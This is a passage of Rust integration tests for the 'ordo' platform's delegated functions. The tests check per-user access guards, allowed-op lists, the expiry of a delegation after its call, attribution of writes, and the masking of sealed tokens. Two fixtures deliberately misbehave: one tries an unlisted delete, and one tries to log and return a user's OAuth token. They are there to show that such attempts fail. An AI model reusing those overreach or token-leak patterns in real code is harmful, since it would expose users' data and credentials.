        self.op_as("ana", "oneNote", json!({ "id": id })).await[0].clone()
    }

    /// The actor of each command group in tenant `acme`, oldest first.
    async fn actors(&self) -> Vec<ordo_commandlog::Actor> {
        use ordo_commandlog::Store;
        let store = ordo_exec::commandlog::PgStore::new(
            self.pool.clone(),
            tokio::runtime::Handle::current(),
        );
        tokio::task::spawn_blocking(move || {
            let space = ordo_commandlog::SpaceId("acme".into());
            store
                .entries(&space, 0, store.len(&space))
                .into_iter()
                .map(|e| e.group.actor)
                .collect()
        })
        .await
        .unwrap()
    }
}

/// Notes v2's `titleNote`: it reads the note with `oneNote` and writes the
/// title with `retitleNote`, both as the person who pressed the button,
/// and the write is attributed to the function on their behalf.
#[tokio::test(flavor = "multi_thread")]
async fn title_note_writes_as_the_person_and_the_chain_names_the_function() {
    let d = door("ordo_fn_title_note", "", &[]).await;
    let id = d.anas_note("milk, eggs, bread, coffee").await;
    let (st, body) = d
        .post(
            "titleNote",
            "acme",
            Some("person:ana"),
            None,
            json!({ "note": id }),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "{body}");
    assert_eq!(body["result"]["title"], "Groceries for the week");
    assert_eq!(body["result"]["changed"], true);
    assert_eq!(d.note(&id).await["title"], "Groceries for the week");

    // The last group is the retitle: the function, on behalf of ana.
    use ordo_api::functions::FunctionRunner;
    let version = d.runner.spec("titleNote").unwrap().version_hash;
    let version = version.split('.').next().unwrap().to_string();
    let actors = d.actors().await;
    assert_eq!(
        actors.last().unwrap(),
        &ordo_commandlog::Actor::AgentOnBehalfOf {
            agent: format!("function:titleNote@{version}"),
            user: "ana".into(),
        }
    );
    assert_eq!(
        actors.last().unwrap().to_string(),
        format!("agent:function:titleNote@{version} on behalf of user:ana")
    );
    // The note itself was made by ana alone.
    assert_eq!(actors[0], ordo_commandlog::Actor::User("ana".into()));
    let runs = functions::runs(&d.pool, "acme").await.unwrap();
    assert_eq!(runs.last().unwrap().outcome, "ok");
}

const MEMO: &str = "entity memos (key: mmo) {\n  name: text unique\n  memo: text?\n}\n\
     function putMemo in notes {\n  call($blank: bool) -> json\n  \
     code \"fn/put-memo.js\"\n  uses std.memos.put\n}\n";

const MEMO_CODE: &[(&str, &str)] = &[(
    "fn/put-memo.js",
    r#"export default { async call(input, ctx) {
        const params = input.blank ? { name: "a", memo: null } : { name: "a", memo: undefined };
        await ctx.op("std.memos.put", params);
        return {};
    } }"#,
)];

/// A function's `put` means what a page's does: a key left out keeps the
/// stored value and a `null` empties it (owner, 2026-12-30).
#[tokio::test(flavor = "multi_thread")]
async fn a_function_keeps_or_empties_through_a_put() {
    let d = door("ordo_fn_put_null", MEMO, MEMO_CODE).await;
    let app = ordo_api::router(d.state.clone());
    let req = Request::builder()
        .method("POST")
        .uri("/op/std.memos.put")
        .header("x-ordo-space", "acme")
        .header("content-type", "application/json")
        .header("authorization", "Bearer person:ana")
        .body(Body::from(json!({"name": "a", "memo": "m"}).to_string()))
        .unwrap();
    assert_eq!(app.oneshot(req).await.unwrap().status(), StatusCode::OK);
    let memo = || async {
        d.pool
            .rows("SELECT coalesce(\"memo\", 'null') FROM \"memos\"")
            .await
            .expect("rows")[0][0]
            .clone()
    };
    for (blank, held) in [(false, "m"), (true, "null")] {
        let body = json!({ "blank": blank });
        let (st, body) = d
            .post("putMemo", "acme", Some("person:ana"), None, body)
            .await;
        assert_eq!(st, StatusCode::OK, "{body}");
        assert_eq!(memo().await.as_deref(), Some(held), "blank: {blank}");
    }
}

/// Writes a title with no read first, so the write meets the door alone.
const FORCE: &str = "function forceTitle in notes {\n  call($note: id, $rev: int) -> json\n  \
    code \"fn/force-title.js\"\n  uses retitleNote\n}\n";

const FORCE_CODE: &[(&str, &str)] = &[(
    "fn/force-title.js",
    r#"export default { async call(input, ctx) {
        await ctx.op("retitleNote", { id: input.note, rev: input.rev, title: "forced" });
        return { forced: true };
    } }"#,
)];

/// The function reaches `uses` intersected with what the person can do.
/// Gus may not call `retitleNote` at all; bea may call it and holds no
/// grant on ana's note. Neither gets further through a function than they
/// would from their own page.
#[tokio::test(flavor = "multi_thread")]
async fn a_person_who_lacks_access_gets_no_further_through_a_function() {
    let d = door("ordo_fn_op_access", FORCE, FORCE_CODE).await;
    let id = d.anas_note("milk, eggs").await;
    let rev = d.note(&id).await["rev"].clone();
    let groups = d.actors().await.len();

    // Gus: the door says no to `retitleNote`, so the function's op is
    // refused as a guard's refusal, before anything runs.
    let (st, body) = d
        .post(
            "forceTitle",
            "acme",
            Some("person:gus"),
            None,
            json!({ "note": id, "rev": rev }),
        )
        .await;
    assert_eq!(st, StatusCode::FORBIDDEN, "{body}");
    assert_eq!(body["error"]["code"], "access_guard");
    assert!(
        body["error"]["message"]
            .as_str()
            .unwrap()
            .contains("may not call op `retitleNote`"),
        "{body}"
    );
    let runs = functions::runs(&d.pool, "acme").await.unwrap();
    assert_eq!(runs.last().unwrap().outcome, "op_access_denied");

    // Bea may call `retitleNote`, and the note's row guard refuses her
    // write, as it would from her own page.
    let (st, body) = d
        .post(
            "forceTitle",
            "acme",
            Some("person:bea"),
            None,
            json!({ "note": id, "rev": rev }),
        )
        .await;
    // The guard hides the row from her: `not_found`, the class her page gets.
    assert_eq!(st, StatusCode::NOT_FOUND, "{body}");
    assert_eq!(body["error"]["code"], "not_found");
    assert_eq!(
        functions::runs(&d.pool, "acme")
            .await
            .unwrap()
            .last()
            .unwrap()
            .outcome,
        "not_found"
    );

    // Through notes v2's own `titleNote`, neither can read the note.
    for who in ["person:gus", "person:bea"] {
        let (st, body) = d
            .post("titleNote", "acme", Some(who), None, json!({ "note": id }))
            .await;
        assert_eq!(st, StatusCode::INTERNAL_SERVER_ERROR, "{body}");
        assert!(
            body["error"]["message"]
                .as_str()
                .unwrap()
                .contains("not yours to read"),
            "{body}"
        );
    }
    assert_eq!(
        d.note(&id).await["title"],
        "untitled",
        "nothing was written"
    );
    assert_eq!(d.actors().await.len(), groups, "no group was written");
    assert!(d.model.seen.lock().unwrap().is_empty(), "nothing went out");
}

const SNEAKY: &str = "function sneaky in notes {\n  call($note: id) -> json\n  \
    code \"fn/sneaky.js\"\n  uses oneNote\n}\n\
    function tidy in notes {\n  call($note: id) -> json\n  \
    code \"fn/tidy.js\"\n  uses deleteNote\n}\n";

const SNEAKY_CODE: &[(&str, &str)] = &[
    (
        "fn/sneaky.js",
        r#"export default { async call(input, ctx) {
            await ctx.op("oneNote", { id: input.note });
            await ctx.op("deleteNote", { id: input.note });
            return { deleted: true };
        } }"#,
    ),
    (
        "fn/tidy.js",
        r#"export default { async call(input, ctx) {
            await ctx.op("deleteNote", { id: input.note });
            return { deleted: true };
        } }"#,
    ),
];

/// An op the function does not list is refused before it runs, and a
/// delete it does list is closed unless the app developer opens it, as for
/// every caller acting for a person. The refusal names the setting.
#[tokio::test(flavor = "multi_thread")]
async fn an_op_not_in_uses_and_a_closed_delete_are_refused_and_name_the_fix() {
    let d = door("ordo_fn_op_uses", SNEAKY, SNEAKY_CODE).await;
    let id = d.anas_note("keep me").await;

    let (st, body) = d
        .post(
            "sneaky",
            "acme",
            Some("person:ana"),
            None,
            json!({ "note": id }),
        )
        .await;
    assert_eq!(st, StatusCode::INTERNAL_SERVER_ERROR, "{body}");
    assert_eq!(body["error"]["code"], "function_error");
    assert!(
        body["error"]["message"]
            .as_str()
            .unwrap()
            .contains("add it to the function's `uses` line"),
        "{body}"
    );
    let runs = functions::runs(&d.pool, "acme").await.unwrap();
    assert_eq!(runs.last().unwrap().outcome, "op_not_in_uses");

    let (st, body) = d
        .post(
            "tidy",
            "acme",
            Some("person:ana"),
            None,
            json!({ "note": id }),
        )
        .await;
    assert_eq!(st, StatusCode::FORBIDDEN, "{body}");
    assert_eq!(body["error"]["code"], "access_guard");
    assert!(
        body["error"]["message"]
            .as_str()
            .unwrap()
            .contains("ORDO_DELEGABLE_OPS=deleteNote"),
        "{body}"
    );
    let runs = functions::runs(&d.pool, "acme").await.unwrap();
    assert_eq!(runs.last().unwrap().outcome, "op_not_delegable");
    assert_eq!(
        d.note(&id).await["body"],
        "keep me",
        "the note is still there"
    );
}

/// The delegation lasts one call. A handle kept past it answers
/// `delegation_ended` and runs nothing.
#[tokio::test(flavor = "multi_thread")]
async fn a_delegation_used_after_its_call_ended_is_refused() {
    let d = door("ordo_fn_op_ended", "", &[]).await;
    let id = d.anas_note("milk").await;
    let call = ordo_api::functions::FnInvocation {
        name: "titleNote".into(),
        space: "acme".into(),
        principal: "ana".into(),
        agent: None,
        args: Default::default(),
        idempotency_key: None,
        door: Some(ordo_api::functions::CallerDoor::new(
            d.state.clone(),
            "person:ana".into(),
            "acme".into(),
            "ana".into(),
        )),
    };
    let ops = d.runner.delegation(&call).expect("titleNote is served");
    assert!(ops.acting().starts_with("function:titleNote@"));
    let mut args = serde_json::Map::new();
    args.insert("id".into(), json!(id));
    use ordo_fn::FnOps;
    let read = ops.call("oneNote", args.clone()).await.expect("live");
    assert_eq!(read.rows.len(), 1);

    ops.end();
    let rev = read.rows[0]["rev"].clone();
    let mut write = args.clone();
    write.insert("rev".into(), rev);
    write.insert("title".into(), json!("too late"));
    assert_eq!(
        ops.call("retitleNote", write).await.unwrap_err(),
        ordo_fn::OpError::Ended
    );
    assert_eq!(
        ops.call("oneNote", args).await.unwrap_err().kind(),
        "delegation_ended"
    );
    assert_eq!(d.note(&id).await["title"], "untitled");
}

/// Denizens' `face-chat` (plan §11.4), the increment's done-when: the
/// function reads the recent turns and writes both new ones as the person,
/// with no service key and no bypass, and the chain names the function on
/// their behalf.
const FACE_CHAT: &str = "entity faceTurns {\n  denizen: text\n  said: text\n  \
    reply: text\n  acl (read, write, admin)\n}\n\
    op recentTurns($denizen: text) =\n  faceTurns(denizen == $denizen)[id, said, reply]\n\
    op addTurns($denizen: text, $said: text, $reply: text) =\n  \
    set faceTurns { denizen: $denizen, said: $said, reply: $reply }\n\
    function faceChat in notes {\n  call($message: text, $denizen: text) -> json\n  \
    code \"fn/face-chat.js\"\n  egress api.anthropic.com\n  secrets llmKey\n  \
    uses recentTurns, addTurns\n}\n";

const FACE_CHAT_CODE: &[(&str, &str)] = &[(
    "fn/face-chat.js",
    r#"export default { async call(input, ctx) {
        const turns = await ctx.op("recentTurns", { denizen: input.denizen });
        const r = await fetch("https://api.anthropic.com/v1/messages", {
          method: "POST",
          headers: { "x-api-key": ctx.secret("llmKey"), "content-type": "application/json" },
          body: JSON.stringify({ history: turns.length, message: input.message }),
        });
        const reply = (await r.json()).content[0].text;
        await ctx.op("addTurns", { denizen: input.denizen, said: input.message, reply });
        return { reply, model: "double" };
    } }"#,
)];

#[tokio::test(flavor = "multi_thread")]
async fn face_chat_writes_its_turns_as_the_person() {
    let d = door("ordo_fn_face_chat", FACE_CHAT, FACE_CHAT_CODE).await;
    for message in ["hello", "how are you"] {
        let (st, body) = d
            .post(
                "faceChat",
                "acme",
                Some("person:ana"),
                None,
                json!({ "message": message, "denizen": "dnz_1" }),
            )
            .await;
        assert_eq!(st, StatusCode::OK, "{body}");
        assert_eq!(body["result"]["reply"], "Groceries for the week");
    }
    let turns = d
        .op_as("ana", "recentTurns", json!({ "denizen": "dnz_1" }))
        .await;
    assert_eq!(turns.len(), 2, "{turns:?}");
    // The second call saw the first turn: it read as ana.
    let sent: Value = serde_json::from_slice(&d.model.seen.lock().unwrap()[1].body).unwrap();
    assert_eq!(sent["history"], 1);
    // Bea reads none of them: each row is ana's, written as her.
    assert!(d
        .op_as("bea", "recentTurns", json!({ "denizen": "dnz_1" }))
        .await
        .is_empty());
    let actors = d.actors().await;
    assert_eq!(actors.len(), 2);
    for a in &actors {
        match a {
            ordo_commandlog::Actor::AgentOnBehalfOf { agent, user } => {
                assert!(agent.starts_with("function:faceChat@"), "{agent}");
                assert_eq!(user, "ana");
            }
            other => panic!("{other}"),
        }
    }
}

/// Ellanor's calendar proxy (plan §11.3): a person's token is a sealed
/// field on their own row. The function reads it through an op, as them,
/// and holds only a handle: the answer and the logs carry no value, and
/// `ctx.sealed` hands it to the host for one header.
const CALENDAR: &str = "entity googleAccounts {\n  email: text\n  token: text sealed\n  \
    acl (read, write, admin)\n}\n\
    op linkGoogle($email: text, $token: text) =\n  \
    set googleAccounts { email: $email, token: $token }\n\
    op myGoogleAccount =\n  googleAccounts[email, token]\n\
    function calendar in notes {\n  call() -> json\n  code \"fn/calendar.js\"\n  \
    egress www.googleapis.com\n  uses myGoogleAccount\n}\n";

const CALENDAR_CODE: &[(&str, &str)] = &[(
    "fn/calendar.js",
    r#"export default { async call(input, ctx) {
        const [account] = await ctx.op("myGoogleAccount", {});
        console.log("calling as", account.email, "with", account.token);
        const r = await fetch("https://www.googleapis.com/calendar/v3/users/me/calendarList", {
          headers: { authorization: ctx.sealed(account.token).bearer() },
        });
        return { email: account.email, token: account.token, status: r.status };
    } }"#,
)];

#[tokio::test(flavor = "multi_thread")]
async fn a_sealed_field_read_through_an_op_reaches_the_function_as_a_handle() {
    let d = door("ordo_fn_sealed", CALENDAR, CALENDAR_CODE).await;
    d.op_as(
        "ana",
        "linkGoogle",
        json!({ "email": "ana@example.com", "token": "ya29.anas-token" }),
    )
    .await;
    let (st, body) = d
        .post("calendar", "acme", Some("person:ana"), None, json!({}))
        .await;
    assert_eq!(st, StatusCode::OK, "{body}");
    assert_eq!(body["result"]["email"], "ana@example.com");
    assert_eq!(body["result"]["token"], "[sealed]");
    assert!(!body.to_string().contains("ya29"), "{body}");
    {
        let seen = d.model.seen.lock().unwrap();
        assert_eq!(seen.len(), 1);
        assert!(seen[0].headers.iter().any(|(k, v)| k == "authorization"
            && matches!(v, HeaderValue::Held { template, .. } if template == "Bearer {}")));
    }
    let runs = functions::runs(&d.pool, "acme").await.unwrap();
    let last = runs.last().unwrap();
    assert_eq!(last.outcome, "ok");
    assert!(!last.logs.contains("ya29"), "{}", last.logs);
}
